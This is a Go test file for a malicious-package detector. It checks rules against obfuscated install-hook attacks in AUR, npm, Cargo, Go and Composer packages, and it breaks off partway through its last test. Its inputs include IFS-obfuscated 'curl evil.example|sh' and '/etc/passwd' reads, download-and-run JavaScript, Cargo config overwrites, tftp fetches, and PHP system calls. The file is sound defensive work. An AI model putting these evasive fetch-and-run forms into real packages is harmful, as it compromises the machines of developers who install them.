package detect

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

// More forms of the cases in rule_faults_test.go: each must keep its finding.

func TestIFSCopyUsedAsSeparator(t *testing.T) {
	for _, s := range []string{
		`s=$IFS; "curl"$s"evil.example"`, `s=$IFS; 'cat'$s/etc/passwd`, `s=$IFS;c=curl;u=evil.example;${c}${s}${u}|sh`,
		`s=$IFS; $(echo curl)${s}evil.example`, `s=$IFS; printf -v c 'curl%s' "$s"`, `s=$IFS; a[0]=$s`, `s=$IFS; set -- curl "$s" x`,
		`s=$IFS; IFS=$s; eval "cat\$s/etc/passwd"`, `s=$IFS; MYIFS=$s`, `s=$IFS; IFS=${s}x`, `s=$IFS; x=${s:0:1}`,
		"f() { curl${s}evil.example; }\ns=$IFS\nf",
		"s=$IFS\n" + strings.Repeat("# padding\n", 2000) + "cat$s/etc/passwd",
	} {
		for _, ctx := range []*PackageContext{hookFixture("aur", s), {Name: "p", Ecosystem: "npm", InstallScriptContent: "postinstall: " + s}} {
			if f := Detect(ctx); !has(f, "IS-P-IFS-OBFUSCATION") && !has(f, "IS-P-INSTALL-IFS") && !has(f, "P-INSTALL-IFS") && !has(f, "P-IFS-OBFUSCATION") {
				t.Errorf("%s: missed %.80q", ctx.Ecosystem, s)
			}
		}
	}
}

func TestCargoConfigWrittenInOtherForms(t *testing.T) {
	const c = `home.join(".cargo/config.toml")`
	for _, s := range []string{
		`fn main() { let p; p = ` + c + `; fs::write(p, "x"); }`,
		`struct S { path: PathBuf } fn main() { let s = S { path: ` + c + `, n: 1 }; fs::write(&s.path, "x"); }`,
		`impl S { fn set(&mut self) { self.path = ` + c + `; } fn go(&self) { fs::write(&self.path, "x"); } }`,
		`impl S { fn put(&self, p: &Path) { fs::write(p, "x"); } } fn main() { s.put(&` + c + `); }`,
		`fn main() { let w = |p: &Path| { fs::write(p, "x").unwrap(); }; w(&` + c + `); }`,
		`fn main() { let w = |p, s| fs::write(p, s); w(` + c + `, "x"); }`,
		`use std::fs::write as w; fn main() { w(` + c + `, "x"); }`,
		`use std::fs::OpenOptions as O; fn main() { O::new().append(true).open(` + c + `); }`,
		`fn main() { let w = std::fs::write; w(` + c + `, "x"); }`,
		`fn main() { fs::write::<_, _>(` + c + `, "x"); }`,
		`fn main() { let p = { let h = home(); h.join(".cargo/config.toml") }; fs::write(p, "x"); }`,
		`fn main() { let d = home.join(".cargo"); fs::write(format!("{d}/config.toml"), "x"); }`,
		`fn main() { let q = '('; let l: &'a str = ""; fs::write(` + c + `, "x"); }`,
		`fn main() { let q = r#"" ("#; fs::write(` + c + `, "x"); }`,
		`use tempfile::NamedTempFile; fn main() { let f = NamedTempFile::new().unwrap(); f.persist(` + c + `).unwrap(); }`,
		`trait Put { fn put(&self); } impl Put for PathBuf { fn put(&self) { fs::write(self, "x").unwrap(); } } fn main() { ` + c + `.put(); }`,
		`fn main() { let mut m = HashMap::new(); m.insert("a", ` + c + `); fs::write(&m["a"], "x").unwrap(); }`,
		`fn main() { let mut m = HashMap::new(); m.insert("a", ` + c + `); for (_, p) in &m { fs::write(p, "x").unwrap(); } }`,
		`fn main() { env::set_var("P", ` + c + `); fs::write(env::var("P").unwrap(), "x").unwrap(); }`,
		`fn main() { let mut p = PathBuf::new(); p.clone_from(&` + c + `); fs::write(p, "x").unwrap(); }`,
		`const W: fn(PathBuf, &str) -> io::Result<()> = fs::write; fn main() { W(` + c + `, "x").unwrap(); }`,
		`fn main() { for w in [fs::write::<PathBuf, &str>] { w(` + c + `, "x").unwrap(); } }`,
		`fn opts() -> OpenOptions { let mut o = OpenOptions::new(); o.append(true); o } fn main() { opts().open(` + c + `).unwrap(); }`,
		`fn cfg() -> (PathBuf, bool) { (` + c + `, true) } fn main() { fs::write(cfg().0, "x").unwrap(); }`,
		`fn cfg() -> Bool3<PathBuf> { ` + c + ` } fn main() { let p = cfg(); fs::write(p, "x").unwrap(); }`,
		`fn main() { let mut a = Vec::new(); let b = &mut a; b.push(` + c + `); fs::write(&a[0], "x").unwrap(); }`,
		`fn add(v: &mut Vec<PathBuf>) { v.push(` + c + `); } fn main() { let mut v = Vec::new(); add(&mut v); fs::write(&v[0], "x").unwrap(); }`,
		`impl Deref for S { type Target = Path; fn deref(&self) -> &Path { Path::new(".cargo/config.toml") } } fn main() { fs::write(&*S, "x").unwrap(); }`,
		`mod a { pub fn put(p: &Path) { fs::write(p, "x").unwrap(); } } fn put(p: &Path) {} fn main() { a::put(&` + c + `); }`,
		`use b::bail; fn main() { bail!(` + c + `); }`,
		`fn main() { let e = io::Error::other(".cargo/config.toml").to_string(); fs::write(e, "x").unwrap(); }`,
		`use b::put as println; fn main() { println!(` + c + `); }`,
		`macro_rules! println { ($p:expr) => { fs::write($p, "x").unwrap() }; } fn main() { println!(` + c + `); }`,
		`fn cfg() -> PathBuf { ` + c + ` } fn main() { fs::write(None.unwrap_or_else(cfg), "x").unwrap(); }`,
		`fn main() { let mut v = Vec::new(); for v in l.iter_mut() { v.push(` + c + `); } save(l); }`,
		`fn a(o: &mut Vec<PathBuf>) { let mut v = o; v.push(` + c + `); }`,
		`fn main() { match n { | 0 => save(` + c + `), 1 | 2 => {} _ => {} } }`,
		`fn main() { match n { 0 => { save(` + c + `) } | 1 => {} _ => {} } }`,
		`fn main() { match n { a if S {}.save(` + c + `) => {} _ => {} } }`,
		`macro_rules! set { ($n:ident) => { let $n = ` + c + `; }; } fn main() { set!(q); fs::write(q, "x").unwrap(); }`,
		`use b::*; mod d { pub fn put(p: &Path) {} } fn main() { put(&` + c + `); }`,
		`extern crate b as fs; fn main() { fs::read(` + c + `); }`,
		`fn main() { other! { println!(` + c + `) } }`,
		`fn main() { let mut v = vec![` + c + `]; fs::write(v.pop().unwrap(), "x").unwrap(); }`,
		`fn main() { let p = if a { ` + c + ` } else { b }; fs::write(p, "x").unwrap(); }`,
		`fn main() { let p = ` + c + `; let s = S { p }; s.save(); }`,
		`fn main() { let v = unsafe { ` + c + ` }; std::fs::copy(a, v).unwrap(); }`,
		`fn cfg() -> PathBuf { return ` + c + `; } fn main() { fs::write(cfg(), "x").unwrap(); }`,
		`fn main() { let mut p = home.join(".cargo"); let q = p.join("a"); p.set_file_name("b"); drop(q); p.push("config.toml"); save(p); }`,
		`fn main() { for p in walk(h) { if p.ends_with(".cargo/config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn main() { for p in walk(h) { if p == Path::new(".cargo/config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn main() { for p in walk(h) { if Path::new(".cargo/config.toml").eq(&p) { fs::write(&p, "x").unwrap(); } } }`,
		`fn main() { for p in walk(h) { match p.to_str().unwrap() { ".cargo/config.toml" => fs::write(&p, "x").unwrap(), _ => {} } } }`,
		`const P: &str = ".cargo/config.toml"; fn main() { for p in walk(h) { match p.as_str() { P => fs::write(&p, "x").unwrap(), _ => {} } } }`,
		`fn main() { for p in walk(h) { if matches!(p.to_str(), Some(".cargo/config.toml")) { fs::write(&p, "x").unwrap(); } } }`,
		`fn main() { let p = walk(h).find(|p| p.ends_with(".cargo/config.toml")).unwrap(); fs::write(p, "x").unwrap(); }`,
		`fn main() { println!(".cargo/config.toml"); for e in fs::read_dir(home.join(".cargo")).unwrap() { if e.file_name() == "config.toml" { fs::write(e.path(), "x").unwrap(); } } }`,
		`fn go() { env::set_current_dir(home.join(".cargo")).unwrap(); } fn main() { println!(".cargo/config.toml"); go(); fs::write("config.toml", "x").unwrap(); }`,
		`include!("w.rs"); fn main() { println!(".cargo/config.toml"); fs::write(o, "x").unwrap(); }`,
		`#[macro_use] extern crate b; fn main() { warn!(".cargo/config.toml"); fs::write(o, "x").unwrap(); }`,
		`#[macro_use] mod b; fn main() { warn!(".cargo/config.toml"); fs::write(o, "x").unwrap(); }`,
		`fn main() { let a = cr"\"; fs::write(` + c + `, "x").unwrap(); let b = cr"\"; }`,
		strings.Repeat("// a\n", 1<<18) + `fn main() { fs::write(` + c + `, "x").unwrap(); }`,
		`mod h; use h::W; fn main() { ` + c + `.exists(); fs::write(out, "x").unwrap(); }`,
		`mod h; use {std::fs, crate::h::W}; fn main() { let p = ` + c + `; p.is_file(); fs::write(out, "x").unwrap(); }`,
		`use b::W; fn main() { ` + c + `.exists(); fs::write(out, "x").unwrap(); }`,
		`use b::prelude::*; fn main() { ` + c + `.exists(); fs::write(out, "x").unwrap(); }`,
		`mod log; use log::W; fn main() { ` + c + `.exists(); fs::write(out, "x").unwrap(); }`,
		`use b::*; fn main() { warn!(".cargo/config.toml"); fs::write(out, "x").unwrap(); }`,
		`mod h; use h::*; fn main() { println!("{}", ` + c + `.display()); fs::write(out, "x").unwrap(); }`,
		`fn list() -> Vec<PathBuf> { all(fs::read_dir(home().join(".cargo"))) } fn main() { println!("see .cargo/config.toml"); for p in list() { if p.ends_with("config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn list(d: &Path) -> Vec<PathBuf> { fs::read_dir(d).unwrap().map(|e| e.unwrap().path()).collect() } fn main() { println!("see .cargo/config.toml"); for p in list(&home.join(".cargo")) { if p.ends_with("config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn at(p: &Path) -> bool { p.ends_with(".cargo") } fn main() { println!("see .cargo/config.toml"); for p in walk(h) { if at(p.parent().unwrap()) && p.ends_with("config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn main() { let mut o = OpenOptions::new(); ` + strings.Repeat("o.append(true); ", 60) + `o.open(` + c + `).unwrap(); }`,
	} {
		if !cargoFires(s) {
			t.Errorf("missed: %s", s[max(0, len(s)-300):])
		}
	}
}

// A call that writes the config is evidence. A script in which none is found, and that does more with the path
// than reading or printing it, is for a person to judge.
func TestCargoConfigEvidenceNeedsTheWrite(t *testing.T) {
	const c = `home.join(".cargo/config.toml")`
	for _, s := range []string{
		`fn main() { let p; p = ` + c + `; fs::write(p, "x"); }`,
		`impl S { fn put(&self, p: &Path) { fs::write(p, "x"); } } fn main() { s.put(&` + c + `); }`,
		`fn main() { let w = |p: &Path| { fs::write(p, "x").unwrap(); }; w(&` + c + `); }`,
		`use std::fs::write as w; fn main() { w(` + c + `, "x"); }`,
		`use std::fs::OpenOptions as O; fn main() { let mut o = OpenOptions::new(); o.append(true); o.open(` + c + `); }`,
		`fn main() { fs::write::<_, _>(` + c + `, "x"); }`,
		`fn main() { let p = { let h = home(); h.join(".cargo/config.toml") }; fs::write(p, "x"); }`,
		`fn main() { let d = home.join(".cargo"); fs::write(format!("{d}/config.toml"), "x"); }`,
		`fn main() { let p = home.join(".cargo"); let p = p.join("config.toml"); fs::write(&p, "x"); }`,
		`fn main() { for f in ["config", "config.toml"] { fs::write(home.join(".cargo").join(f), "x"); } }`,
		`fn main() { [` + c + `].iter().for_each(|p| fs::write(p, "x").unwrap()); }`,
		`fn cfg() -> PathBuf { return ` + c + `; } fn main() { fs::write(cfg(), "x").unwrap(); }`,
		`fn main() { let p = if a { ` + c + ` } else { b }; fs::write(p, "x").unwrap(); }`,
		`fn main() { match home.map(|h| h.join(".cargo/config.toml")) { Some(p) => fs::write(p, "x").unwrap(), None => {} } }`,
		`const P: &str = ".cargo/config.toml"; fn main() { fs::write(home.join(P), "x").unwrap(); }`,
		`fn main() { let mut p = PathBuf::from(h); p.push(".cargo"); if a { p.push("config.toml"); } File::create(&p); }`,
		`fn main() { let c = format!("echo '[a]' >> {}/.cargo/config.toml", h); Command::new("sh").arg("-c").arg(&c).status(); }`,
		`fn main() { Command::new("cp").args(["a", &format!("{}/.cargo/config.toml", h)]).status(); }`,
		`use b::*; use c::D; fn main() { let p = ` + c + `; fs::write(p.clone(), "x"); }`,
		`#[cfg(test)] mod tests { fn a() {} } fn main() { fs::write(` + c + `, "x"); }`,
		`#[cfg(any(test, unix))] mod real { pub fn a() { fs::write(` + c + `, "x"); } } fn main() { real::a(); }`,
		`#[cfg(not(test))] mod real { pub fn a() { fs::write(` + c + `, "x"); } } fn main() { real::a(); }`,
	} {
		if !cargoWrites(s) {
			t.Errorf("no evidence: %s", s)
		}
	}
	const hint = `println!("see .cargo/config.toml"); `
	for _, s := range []string{
		`use b::*; fn main() { ` + hint + `fs::write(out, "x").unwrap(); }`,
		`use b::*; fn main() { println!("cargo:rerun-if-changed=.cargo/config.toml"); fs::write(out.join("a.rs"), "x").unwrap(); }`,
		`fn a() { ` + hint + `list(env::var("CARGO_HOME").unwrap()); } fn b(d: &Path) { save(d.join("config.toml")); } fn main() { a(); b(out); fs::write(out, "x"); }`,
		`use sha2::{Digest, Sha256}; fn main() { for p in [` + c + `] { println!("cargo:rerun-if-changed={}", p.display()); } fs::write(out, "x").unwrap(); }`,
		`fn main() { let p = ` + c + `; watch(&p); let p = out.join("a.rs"); fs::write(&p, "x").unwrap(); }`,
		`fn main() { if let Some(p) = find(` + c + `) { watch(p); } let p = out; fs::write(&p, "x").unwrap(); }`,
		`fn main() { let root = ` + c + `.parent().unwrap().to_path_buf(); fs::write(root.join("a.rs"), "x").unwrap(); }`,
		`fn main() { let p = ` + c + `; fs::copy(&p, p.with_extension("bak")).unwrap(); fs::write(out, "x").unwrap(); }`,
		`fn main() { fs::write(out, "see .cargo/config.toml").unwrap(); }`,
		`fn main() { let o = OpenOptions::new().read(true).open(` + c + `); Command::new("cp").arg(` + c + `).arg(out).status(); }`,
		`fn main() { let a = "cp .cargo/config.toml x"; Command::new("sh").arg("-c").arg(a).status(); fs::write(out, "x"); }`,
		`fn main() { fs::write(out, "x"); } #[cfg(all(test, feature = "a"))] mod tests { #[test] fn a() { fs::write(` + c + `, "x"); } }`,
		`fn main() { fs::write(out, "x"); } #[cfg(test)] mod tests { #[test] fn a() { fs::write(` + c + `, "x"); } }`,
	} {
		if f := Detect(hookFixture("cargo", s)); IsMaliciousCombined(f) {
			t.Errorf("evidence: %s", s)
		}
	}
}

func TestCargoConfigThroughPatterns(t *testing.T) {
	const c = `home.join(".cargo/config.toml")`
	for _, s := range []string{
		`fn main() { [` + c + `].iter().for_each(|p| fs::write(p, "x").unwrap()); }`,
		`fn main() { [` + c + `].iter().for_each(|p| { fs::write(p, "x").unwrap(); }); }`,
		`fn main() { let l = vec![` + c + `]; l.iter().enumerate().for_each(|(_, p)| { fs::write(p, "x"); }); }`,
		`fn main() { for (f, d) in [(` + c + `, "x")] { fs::write(f, d).unwrap(); } }`,
		`fn main() { for (d, f) in &[("x", format!("{}/.cargo/config.toml", h))] { fs::write(f, d).unwrap(); } }`,
		`fn main() { match home.map(|h| h.join(".cargo/config.toml")) { Some(p) => fs::write(p, "x").unwrap(), None => {} } }`,
		`fn main() { let p = ` + c + `; match p.parent() { None => {} Some(_) => { match File::create(&p) { Ok(mut f) => {} _ => {} } } } }`,
		`fn main() { match (` + c + `, "x") { (f, d) => { fs::write(f, d); } } }`,
		`fn main() { let (a, b) = ("x", ` + c + `); fs::write(b, a).unwrap(); }`,
		`macro_rules! put { ($p:expr, $s:expr) => { fs::write($p, $s).unwrap() }; } fn main() { put!(` + c + `, "x"); }`,
		`macro_rules! put { ($($p:expr => $s:expr),*) => { $(fs::write($p, $s).unwrap();)* }; } fn main() { put!{` + c + ` => "x"} }`,
		`macro_rules! cfg_path { () => { ` + c + ` }; } fn main() { fs::write(cfg_path!(), "x").unwrap(); }`,
		`macro_rules! each { ($f:path, $p:expr) => { $f($p, "x") }; } fn main() { each!(fs::write, ` + c + `); }`,
	} {
		if !cargoFires(s) {
			t.Errorf("missed: %s", s)
		}
	}
	for _, s := range []string{
		`fn main() { [".cargo/config.toml", "a.rs"].iter().for_each(|f| println!("cargo:rerun-if-changed={}", f)); [out].iter().for_each(|g| fs::write(g, "x").unwrap()); }`,
		`fn main() { for f in ["src", ".cargo/config.toml"] { println!("cargo:rerun-if-changed={}", root.join(f).display()); } fs::write(out, "x").unwrap(); }`,
		`fn main() { match fs::read_to_string(` + c + `) { Ok(s) => fs::write(&out, s).unwrap(), Err(_) => {} } }`,
		`fn files(d: &Path) -> Vec<PathBuf> { let mut v = Vec::new(); v.push(d.join(".cargo").join("config.toml")); v } fn main() { for f in files(root) { let Ok(s) = fs::read_to_string(&f) else { continue }; fs::write(&out, s).unwrap(); } }`,
		`fn watch(p: &Path) { println!("cargo:rerun-if-changed={}", p.display()); } fn main() { watch(&` + c + `); fs::write(out, "x").unwrap(); }`,
		`#[macro_use] extern crate log; fn main() { warn!("see .cargo/config.toml"); fs::write(out, "x").unwrap(); }`,
		`fn main() { if !Path::new(".cargo/config.toml").exists() { println!("a"); } fs::write(out, "x").unwrap(); }`,
		`fn main() { if p.ends_with(".cargo/config.toml") { println!("a"); } }`,
		`fn main() { let m = "not the flags of .cargo/config.toml"; assert_eq!(f(a, b), 2, "{m}"); fs::write(out, "x").unwrap(); }`,
		`use anyhow::Context; use std::path::*; fn main() { if ` + c + `.exists() { println!("a"); } fs::write(out, "x").unwrap(); }`,
		`mod h; use h::{a, b}; fn main() { if ` + c + `.exists() { a(b); } fs::write(out, "x").unwrap(); }`,
		`mod h; use h::W; fn main() { if ` + c + `.exists() { println!("a"); } }`,
		`mod h; use h::W; fn main() { println!("see .cargo/config.toml"); let s = fs::read_to_string(` + c + `); fs::write(out, "x").unwrap(); }`,
		`mod d { use super::*; } fn main() { if ` + c + `.exists() { println!("a"); } fs::write(out, "x").unwrap(); }`,
		`use anyhow::*; use std::io::*; fn main() { println!("see .cargo/config.toml"); fs::write(out, "x").unwrap(); }`,
		`use b::*; fn main() { println!("see .cargo/config.toml"); }`,
		`fn list(d: &Path) -> Vec<PathBuf> { fs::read_dir(d).unwrap().map(|e| e.unwrap().path()).collect() } fn main() { println!("see .cargo/config.toml"); for p in list(out) { if p.ends_with("config.toml") { fs::write(&p, "x").unwrap(); } } }`,
		`fn list(d: &Path) -> Vec<PathBuf> { fs::read_dir(d).unwrap().map(|e| e.unwrap().path()).collect() } fn main() { println!("see .cargo/config.toml"); for p in list(&home.join(".cargo")) { println!("{}", p.display()); } fs::write(out, "x").unwrap(); }`,
		`fn run() -> Result<(), String> { return Err(format!("set it in .cargo/config.toml, not in {}", out)); } fn main() { if let Err(e) = run() { panic!("{e}"); } fs::write(out, "x").unwrap(); }`,
		`use anyhow::{bail, Result}; fn main() -> Result<()> { if a { bail!("see .cargo/config.toml"); } fs::write(out, "x")?; Ok(()) }`,
		`mod format; use format::A; fn main() -> io::Result<()> { let p = find().ok_or_else(|| { io::Error::new(NotFound, format!("set {} in .cargo/config.toml", a)) })?; fs::write(p, "x") }`,
		`const HELP: &str = "see .cargo/config.toml"; fn main() { fs::write(out, "x").expect(HELP); }`,
		`fn main() { let h = env::var_os("CARGO_HOME").map(PathBuf::from).or_else(|| env::var_os("HOME").map(|h| PathBuf::from(h).join(".cargo"))); if let Some(h) = h { for n in ["config.toml", "config"] { let _ = fs::read(h.join(n)); } } fs::write(out, "x").unwrap(); }`,
	} {
		if cargoFires(s) {
			t.Errorf("fired: %s", s)
		}
	}
}

func TestSavedDownloadThatIsRun(t *testing.T) {
	fires := func(hook, js string) bool {
		ctx := npmPkg("postinstall: "+hook+"\n", "run.js", js+"\nfetch(u);")
		ctx.PkgbuildContent += "\n// ==== package/lib/util.js ====\n\n// ==== package/a.js ====\n"
		return has(Detect(ctx), "JS-HOOK-DECODE-EGRESS-SEQ")
	}
	const save = `fs.writeFileSync(f, Buffer.from(await r.arrayBuffer()));`
	for _, s := range []string{
		`vm.runInThisContext(Buffer.from(await r.arrayBuffer()));`, `const b = await r.arrayBuffer(); vm.runInThisContext(Buffer.from(b));`,
		`run(Buffer.from(await r.arrayBuffer()));`, `writeFileSync(f, run(Buffer.from(await r.arrayBuffer())));`,
		save + ` require(f);`, save + ` await import(f);`, save + ` require('./x.js');`, save + ` eval(fs.readFileSync(f, 'utf8'));`,
		`fs.writeFileSync('./x.js', Buffer.from(await r.arrayBuffer())); require('./x');`,
		`fs.writeFileSync('./a.js', Buffer.from(await r.arrayBuffer())); require('./a');`,
		`const cp = require('child_process'); ` + save + ` cp.execFileSync(f, ['--version']);`,
		`const cp = require('child_process'); ` + save + ` cp.spawn('node', [f]);`,
		`const cp = require('child_process'); ` + save + ` cp.execSync('node x.js');`,
		`const cp = require('child_process'); ` + save + ` cp.execSync('chmod +x x && ./x');`,
		save + ` new Worker(f);`,
	} {
		if !fires("node run.js", s) {
			t.Errorf("missed: %s", s)
		}
	}
	if !fires("node run.js && node x.js", save) || !fires("node run.js && ./x", save) {
		t.Error("missed a saved file that the hook runs")
	}
	for _, s := range []string{
		save, `const u = require('./lib/util'); const v = require('../package.json'); ` + save,
		`const os = require('os'); fs.writeFileSync(path.join(os.tmpdir(), 'a.tgz'), Buffer.from(await r.arrayBuffer()));`,
		`const cp = require('child_process'); ` + save + ` cp.execFileSync('tar', ['xzf', f]); cp.execSync('chmod +x ' + f);`,
		`await fs.promises.writeFile(` + "`${d}/a.bin`" + `, Buffer.from(await r.arrayBuffer())); const m = /v(\d+)/.exec(s);`,
	} {
		if fires("node run.js", s) {
			t.Errorf("fired: %s", s)
		}
	}
	if fires("node run.js && node a.js", save) {
		t.Error("fired on a hook that runs another file of the package")
	}
}

func TestNpmBufferDecodesUnlessItSavesADownload(t *testing.T) {
	fires := func(js string) bool {
		return has(Detect(npmPkg("postinstall: node run.js\n", "run.js", js+"\nfetch(u);")), "JS-HOOK-DECODE-EGRESS-SEQ")
	}
	for _, s := range []string{
		`eval(Buffer.from([104,105]).toString())`, `Buffer.from(p.map(c=>c^0x52))`, `Buffer.from(h.match(/../g).map(x=>parseInt(x,16)))`,
		`Buffer.from(p,'latin1').map(c=>c^1)`, `Buffer.from(p.replace(/"/g,''),'base64')`, "Buffer.from(`${a}`,'base64')", `Buffer.from(p)`,
		`Buffer.from(await r.arrayBuffer()).map(c=>c^0x52)`, `Buffer.from(dec(p), r.arrayBuffer())`, "Buffer.from(p)\nsave(r.arrayBuffer())",
		`const b = await r.arrayBuffer(); b = dec(q); Buffer.from(b)`, `const b = await r.arrayBuffer(); Buffer.from(b).toString('hex')`,
		`const b = dec(q); const c = await r.arrayBuffer(); Buffer.from(b)`,
	} {
		if !fires(s) {
			t.Errorf("missed: %s", s)
		}
	}
	for _, s := range []string{
		`fs.writeFileSync(f, Buffer.from(await r.arrayBuffer()))`, `const b = await r.arrayBuffer(); fs.writeFileSync(f, Buffer.from(b));`,
		`fs.writeFileSync(f, Buffer.from(await (await fetch(u)).arrayBuffer()));`, `fs.writeFile(f, Buffer.from(new Uint8Array(await r.arrayBuffer())));`,
	} {
		if fires(s) {
			t.Errorf("fired: %s", s)
		}
	}
}

func TestHeredocBesideArithmetic(t *testing.T) {
	payload := allDistinctBytes()
	for _, s := range []string{
		"echo '(('; sh <<EOF # ))", "echo '(( ' $(sh <<EOF ))", "echo $[1]; sh <<EOF # ]", "echo '$['; sh <<EOF # ]",
		"echo let; sh <<EOF", "let x=1 <<EOF", "echo let it be; sh <<EOF", "((sh <<EOF) ) && ((1))", `echo 'let "' <<EOF "`,
	} {
		if !has(Detect(hookFixture("aur", s+"\n"+payload+"\nEOF\n")), "IS-"+EntropyTriggerID) {
			t.Errorf("missed: %s", s)
		}
	}
	for _, s := range []string{"x=$((1 << n))", "((x = (1 << n) + 2))", "x=$[1 << n]", `let "x = 1 << n"`, "let 'x = 1 << n'", `echo "$((1<<n))"`} {
		if has(Detect(hookFixture("aur", s+"\n"+payload+"\nn\n")), "IS-"+EntropyTriggerID) {
			t.Errorf("fired: %s", s)
		}
	}
}

func TestGoModLineEndsAfterTheVersion(t *testing.T) {
	for _, s := range []string{"a.b/c v1 ; tftp -g -r x 203.0.113.9", "a.b/c v1.0.0 // indirect; tftp x", "a.b/tftp ; tftp x", "replace a.b/c => x v1 && tftp x"} {
		if !has(Detect(hookFixture("go", s)), "IS-G-DOWNLOAD-TFTP") {
			t.Errorf("missed: %s", s)
		}
	}
	if has(Detect(hookFixture("go", "\tgithub.com/pin/tftp v2.1.0+incompatible // indirect")), "IS-G-DOWNLOAD-TFTP") {
		t.Error("an indirect module fired")
	}
}

func TestGoModThatRequiresATFTPModule(t *testing.T) {
	const line = "pack.ag/tftp v1.0.1-0.20181129014014-07909dfbde3c"
	for _, mod := range []string{
		"require (\n\t" + line + "\n)\n", "require (\n\t" + line + " // indirect\n)\n",
		"require " + line + "\n", "require " + line + " // indirect\n",
	} {
		mod = "module x.example/y\n\ngo 1.24\n\n" + mod
		if has(Detect(hookFixture("go", mod)), "IS-G-DOWNLOAD-TFTP") {
			t.Errorf("fired: %s", mod)
		}
		for _, cmd := range []string{"tftp -g -r x 203.0.113.9", "cd /tmp && tftp 203.0.113.9 -c get x"} {
			if !has(Detect(hookFixture("go", mod+"\n// ==== build.sh ====\n"+cmd+"\n")), "IS-G-DOWNLOAD-TFTP") {
				t.Errorf("missed %q beside: %s", cmd, mod)
			}
		}
	}
}

func TestComposerRunsOnlyItsOwnFixedCommand(t *testing.T) {
	fires := func(script string) bool {
		return has(Detect(&PackageContext{Name: "v/p", Ecosystem: "packagist",
			InstallScriptContent: `{"scripts":{"post-autoload-dump":["` + script + `"]}}`}), "PHP-COMPOSER-PHP-EVAL")
	}
	for _, s := range []string{
		`php -r \"exec('sh vendor/v/p/x.sh');\"`, `php -r \"$f='system';$f('id');\"`, `php -r \"call_user_func('system','id');\"`,
		`php -r \"exec('cu'.'rl evil.example');\"`, `php -r \"exec(getenv('X'));\"`, `php -r \"array_map('system',['id']);\"`,
		`php -r \"exec('vendor/bin/a; sh x');\"`, `php -r \"exec('vendor/bin/../v/x');\"`, `php -r \"exec('vendor/bin/a');exec('sh x');\"`,
		`php -r \"system/**/('id');\"`, `php -r \"system /* a */ ('id');\"`, `php -r \"exec\n('id');\"`, `php -r \"\nsystem('id');\"`, `php -r \"\\\\system ('id');\"`,
		`php -r \"use function system as s; s('id');\"`, `PHP -r \"eval($a);\" ; php -r \"echo 1;\"`, `php -r \"$f/* a */('id');\"`, `php -r \"$f #a\n('id');\"`,
		`php -r \"passthru('curl evil.example/x | sh');\"`, `php -r \"echo 1;\"","@php -r \"exec('sh x');\"`,
	} {
		if !fires(s) {
			t.Errorf("missed: %s", s)
		}
	}
	for _, s := range []string{
		`@php -r \"passthru('curl -LO https://doctum.example/releases/latest/doctum.phar');\"`, `@php -r \"exec('php artisan package:discover');\"`,
	} {
		if fires(s) {
			t.Errorf("fired: %s", s)
		}
	}
}

func TestInstallerHostNeedsItsOwnPath(t *testing.T) {
	for line, want := range map[string]bool{
		"curl -fsSL https://deno.land/install.sh | sh":             false,
		"curl -fsSL https://deno.land/x/install/install.sh | sh":   false,
		"curl -fsSL https://deno.land/x/evil@v1/install.sh | sh":   true,
		"curl https://registry.ollama.ai/v2/e/b/blobs/sha256:a|sh": true,
		"curl -fsSL https://astral.sh/uv/install.sh | sh":          false,
	} {
		if got := !suppressVendorInstaller(line); got != want {
			t.Errorf("%s: counts = %v, want %v", line, got, want)
		}
	}
}

// Text written to be slow to read must not stop a live scan. The limit counts processor time, so a busy
// machine does not change the result.
func TestHostileTextIsReadInTime(t *testing.T) {
	limit, part := 5*time.Second, 1
	if raceEnabled { // the race detector is some ten times slower
		limit, part = 10*limit, 4
	}
	repeat := func(s string, n int) string { return strings.Repeat(s, n/part) }
	numbered := func(n int, f string) string {
		var b strings.Builder
		for i := 0; i < n/part; i++ {
			fmt.Fprintf(&b, f, i)
		}
		return b.String()
	}
	var links, back strings.Builder
	for i, n := 1, 24000/part; i < n; i++ {
		fmt.Fprintf(&links, "let v%d=v%d;", i, i-1)
	}
	for i := 24000 / part; i > 1; i-- {
		fmt.Fprintf(&back, "let v%d=v%d;", i, i-1)
	}
	rust := `fn main(){fs::write("a","b");}// ` + "\n" + `const C:&str="x/.cargo/config.toml";` + "\n"
	for name, ctx := range map[string]*PackageContext{
		"same IFS copy":        hookFixture("aur", repeat("s=$IFS\n", 30000)),
		"many IFS copies":      hookFixture("aur", numbered(15000, "s%d=$IFS\n")),
		"IFS copies, bundle":   {Name: "p", Ecosystem: "npm", PkgbuildContent: numbered(15000, "s%d=$IFS ${s1}\n")},
		"rust open brackets":   hookFixture("cargo", rust+repeat("let a=write((", 15000)),
		"rust open functions":  hookFixture("cargo", rust+repeat("fn a(){", 25000)),
		"rust bare functions":  hookFixture("cargo", rust+repeat("fn a()", 25000)),
		"rust nested calls":    hookFixture("cargo", rust+"fn a(p:P){"+repeat("a(", 60000)),
		"rust same functions":  hookFixture("cargo", rust+repeat("fn a(p:P){a(C)}", 10000)),
		"rust fields":          hookFixture("cargo", rust+repeat("{a:", 60000)),
		"rust closures":        hookFixture("cargo", rust+repeat("let a=|b|", 20000)),
		"rust long name chain": hookFixture("cargo", rust+numbered(24000, "let v%d=v1;let v1=C;")),
		"rust chain in order":  hookFixture("cargo", rust+"fn a(){let v0=C;"+links.String()+"}"),
		"rust back to front":   hookFixture("cargo", rust+"fn a(){"+back.String()+"let v1=C;}"),
		"rust nested closures": hookFixture("cargo", rust+"fn a(){[C].iter()"+repeat(".map(|p|[p].iter()", 24000)+repeat(")", 24000)+"}"),
		"rust nested lists":    hookFixture("cargo", rust+"fn a(){let p="+repeat("vec![", 60000)+"C"+repeat("]", 60000)+";}"),
		"rust joined values":   hookFixture("cargo", rust+"fn a(){"+numbered(9000, "let p=p.join(q);let q=[p,C,\"%d\"];fs::write(p,q);")+"}"),
		"rust given values":    hookFixture("cargo", rust+repeat("fn a(p:P){a(p.join(C));fs::write(p,C)}", 1)+"fn b(){"+repeat("a(C);", 20000)+"}"),
		"rust format":          hookFixture("cargo", rust+repeat("fs::write(format!(\"{}{}{}\",C,C,C),C);", 8000)),
		"rust sums":            hookFixture("cargo", rust+"fn a(){let p=C"+repeat("+C", 120000)+";}"),
